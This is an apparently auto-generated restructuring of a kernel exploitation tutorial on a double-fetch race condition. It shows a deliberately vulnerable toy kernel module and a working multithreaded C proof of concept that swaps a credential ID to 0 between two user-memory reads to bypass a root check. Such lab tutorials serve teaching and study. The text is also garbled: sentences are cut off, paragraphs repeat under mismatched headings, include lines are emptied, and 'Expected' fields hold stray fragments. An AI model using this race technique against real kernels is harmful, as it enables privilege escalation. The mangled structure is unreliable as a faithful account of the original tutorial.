# Double-Fetch

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4B051A7596E262EB`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/kernel/double-fetch/README.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/kernel/double-fetch/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Let's start with a convoluted example, where all we want to do is change the id that the module stores. We are not allowed to set it to 0, as that is the ID of root, but all other values are allowed. The code below will be the contents of the read() function of a kernel. I've removed the boilerplate code mentioned previously, but here are the relevant parts: The program will: Check if the ID we are attempting to switch to is 0 If it is, it doesn't allow us, as we attempted to log in as root Sleep for 1 second (this is just to illustrate the example better, we will remove it later) Compare the password to p4ssw0rd If it is, it will set the id variable to the id in the creds structure

## Concept

Inbetween the two dereferences creds->id, there is a timeframe. Here, we have artificially extended it (by sleeping for one second). We have a race codition - the aim is to switch id in that timeframe. If we do this successfully, we will pass the initial check (as the ID will start off as 900), but by the time it is copied to id, it will have become 0 and we have bypassed the security check. Here's the plan, visually, if it helps: In the waiting period, we swap out the id. {% hint style="info" %} If you are trying to compile your own kernel, you need CONFIG_SMP enabled, because we need to modify it in a different thread! Additionally, you need QEMU to have the flag -smp 2 (or more) to enable

## Objective

Reproduce the documented solution for Double-Fetch and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- A Vulnerable Kernel Module
- Simple Communication
- Simple Communication (command 2)
- Exploiting a Double-Fetch and Switching to ID 0

## Tools

file

## Phases

### analysis: A Vulnerable Kernel Module

Let's start with a convoluted example, where all we want to do is change the id that the module stores. We are not allowed to set it to 0, as that is the ID of root, but all other values are allowed. The code below will be the contents of the read() function of a kernel. I've removed the boilerplate code mentioned previously, but here are the relevant parts: The program will: Check if the ID we are attempting to switch to is 0 If it is, it doesn't allow us, as we attempted to log in as root Slee

```c
#define PASSWORD    "p4ssw0rd"

typedef struct {
    int id;
    char password[10];
} Credentials;

static int id = 1001;

static ssize_t df_write(struct file *filp, const char __user *buf, size_t count, loff_t *f_pos) {
    Credentials *creds = (Credentials *)buf;

    printk(KERN_INFO "[Double-Fetch] Reading password from user...");

    if (creds->id == 0) {
        printk(KERN_ALERT "[Double-Fetch] Attempted to log in as root!");
        return -1;
    }

    // to increase reliability
    msleep(1000);

    if (!strcmp(creds->password, PASSWORD)) {
        id = creds->id;
        printk(KERN_INFO "[Double-Fetch] Password correct! ID set to %d", id);
        return id;
    }

    printk(KERN_ALERT "[Double-Fetch] Password incorrect!");
    return -1;
}
```

### analysis: Simple Communication

Let's say we want to communicate with the module, and we set up a simple C program to do so: We compile this statically (as there are no shared libraries on our VM): As expected, the id variable gets set to 900 - we can check this in dmesg: That all works fine.

```c
#include 
#include 
#include 
#include 
#include 

typedef struct {
    int id;
    char password[10];
} Credentials;

int main() {
    int fd = open("/dev/double_fetch", O_RDWR);
    printf("FD: %d\n", fd);

    Credentials creds;
    creds.id = 900;
    strcpy(creds.password, "p4ssw0rd");

    int res_id = write(fd, &creds, 0);    // last parameter here makes no difference
    printf("New ID: %d\n", res_id);

    return 0;
}
```

**Expected:** $ dmesg
[...]
[    3.104165] [Double-Fetch] Password correct! ID set to 900

### analysis: Simple Communication (command 2)

Let's say we want to communicate with the module, and we set up a simple C program to do so: We compile this statically (as there are no shared libraries on our VM): As expected, the id variable gets set to 900 - we can check this in dmesg: That all works fine.

```bash
gcc -static -o exploit exploit.c
```

**Expected:** $ dmesg
[...]
[    3.104165] [Double-Fetch] Password correct! ID set to 900

### exploitation: Exploiting a Double-Fetch and Switching to ID 0

{% file src="../../../.gitbook/assets/double_fetch_sleep.zip" %} The flaw here is that creds->id is dereferenced twice. What does this mean? The kernel module is passed a reference to a Credentials struct: This is a pointer, and that is perhaps the _most_ important thing to remember. When we interact with the module, we give it _a specific memory address_. This memory address holds the Credentials struct that we define and pass to the module. The kernel does not have a copy - it relies on the us

```c
Credentials *creds = (Credentials *)buf;
```

### exploitation: Exploiting a Double-Fetch and Switching to ID 0 (command 2)

{% file src="../../../.gitbook/assets/double_fetch_sleep.zip" %} The flaw here is that creds->id is dereferenced twice. What does this mean? The kernel module is passed a reference to a Credentials struct: This is a pointer, and that is perhaps the _most_ important thing to remember. When we interact with the module, we give it _a specific memory address_. This memory address holds the Credentials struct that we define and pass to the module. The kernel does not have a copy - it relies on the us

```c
if (creds->id == 0) {
    printk(KERN_ALERT "[Double-Fetch] Attempted to log in as root!");
    return -1;
}
```

### exploitation: Exploiting a Double-Fetch and Switching to ID 0 (command 3)

{% file src="../../../.gitbook/assets/double_fetch_sleep.zip" %} The flaw here is that creds->id is dereferenced twice. What does this mean? The kernel module is passed a reference to a Credentials struct: This is a pointer, and that is perhaps the _most_ important thing to remember. When we interact with the module, we give it _a specific memory address_. This memory address holds the Credentials struct that we define and pass to the module. The kernel does not have a copy - it relies on the us

```c
if (!strcmp(creds->password, PASSWORD)) {
    id = creds->id;
    printk(KERN_INFO "[Double-Fetch] Password correct! ID set to %d", id);
    return id;
}
```

### analysis: A Proof-of-Concept: Switching to ID 0

Inbetween the two dereferences creds->id, there is a timeframe. Here, we have artificially extended it (by sleeping for one second). We have a race codition - the aim is to switch id in that timeframe. If we do this successfully, we will pass the initial check (as the ID will start off as 900), but by the time it is copied to id, it will have become 0 and we have bypassed the security check. Here's the plan, visually, if it helps: In the waiting period, we swap out the id. {% hint style="info" %

```c
// gcc -static -o exploit -pthread exploit.c

#include 
#include 
#include 
#include 
#include 
#include 

void *switcher(void *arg);

typedef struct {
    int id;
    char password[10];
} Credentials;

int main() {
    // communicate with the module
    int fd = open("/dev/double_fetch", O_RDWR);
    printf("FD: %d\n", fd);

    // use a random ID and set the password correctly
    Credentials creds;
    creds.id = 900;
    strcpy(creds.password, "p4ssw0rd");

    // set up the switcher thread
    // pass it a pointer to `creds`, so it can modify it
    pthread_t thread;

    if (pthread_create(&thread, NULL, switcher, &creds)) {
        fprintf(stderr, "Error creating thread\n");
        return -1;
    }

    // now we write the cred struct to the module
    // it should be swapped after about .3 seconds by switcher
    int res_id = write(fd, &creds, 0);

    // write returns the id we switched to
    // if all goes well, that is 0
    printf("New ID: %d\n", res_id);

    // finish thread cleanly
    if (pthread_join(thread, NULL)) {
        fprintf(stderr, "Error joining thread\n");
        return -1;
    }

    return 0;
}

void *switcher(void *arg) {
    Credentials *creds = (Credentials *)arg;

    // wait until the module is sleeping - don't want to change it BEFORE the initial ID check!
    sleep(0.3);

    creds->id = 0;
}
```

**Expected:** returns, so we can't use the main thread.

### analysis: A Proof-of-Concept: Switching to ID 0 (command 2)

Inbetween the two dereferences creds->id, there is a timeframe. Here, we have artificially extended it (by sleeping for one second). We have a race codition - the aim is to switch id in that timeframe. If we do this successfully, we will pass the initial check (as the ID will start off as 900), but by the time it is copied to id, it will have become 0 and we have bypassed the security check. Here's the plan, visually, if it helps: In the waiting period, we swap out the id. {% hint style="info" %

```bash
gcc -static -o exploit -pthread exploit.c
```

**Expected:** returns, so we can't use the main thread.

### analysis: A Proof-of-Concept: Switching to ID 0 (command 3)

Inbetween the two dereferences creds->id, there is a timeframe. Here, we have artificially extended it (by sleeping for one second). We have a race codition - the aim is to switch id in that timeframe. If we do this successfully, we will pass the initial check (as the ID will start off as 900), but by the time it is copied to id, it will have become 0 and we have bypassed the security check. Here's the plan, visually, if it helps: In the waiting period, we swap out the id. {% hint style="info" %

```bash
cpio -i -F initramfs.cpio
```

**Expected:** returns, so we can't use the main thread.

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/kernel/double-fetch/README.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/kernel/double-fetch/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
